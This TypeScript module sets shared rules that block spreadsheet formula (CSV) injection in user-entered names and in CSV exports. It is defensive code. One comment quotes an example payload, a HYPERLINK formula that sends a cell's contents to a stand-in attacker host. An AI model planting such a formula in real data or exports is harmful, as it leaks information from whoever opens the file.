// Shared (client + server) rules for free text typed into forms or imported from spreadsheets.

/** Characters that make Excel, Google Sheets and LibreOffice treat a cell as a formula (OWASP "CSV injection"). */
const FORMULA_START = /^[=+\-@\t\r]/;

export function formulaLike(s: string): boolean {
  return FORMULA_START.test(s);
}

/**
 * Account names and segment labels are refused when they start like a formula: a name such as
 * =HYPERLINK("http://evil.example/?"&A1) would otherwise run when a colleague opens an export.
 * Returns an error message, or null when the text is fine.
 */
export function formulaError(label: string, s: string): string | null {
  return formulaLike(s) ? `${label} cannot start with = + - @ or a tab (spreadsheet apps would run it as a formula)` : null;
}

/** One CSV cell: text that starts like a formula gets a leading apostrophe so spreadsheets show it as text. */
export function csvSafe(v: unknown): unknown {
  return typeof v === "string" && formulaLike(v) ? `'${v}` : v;
}
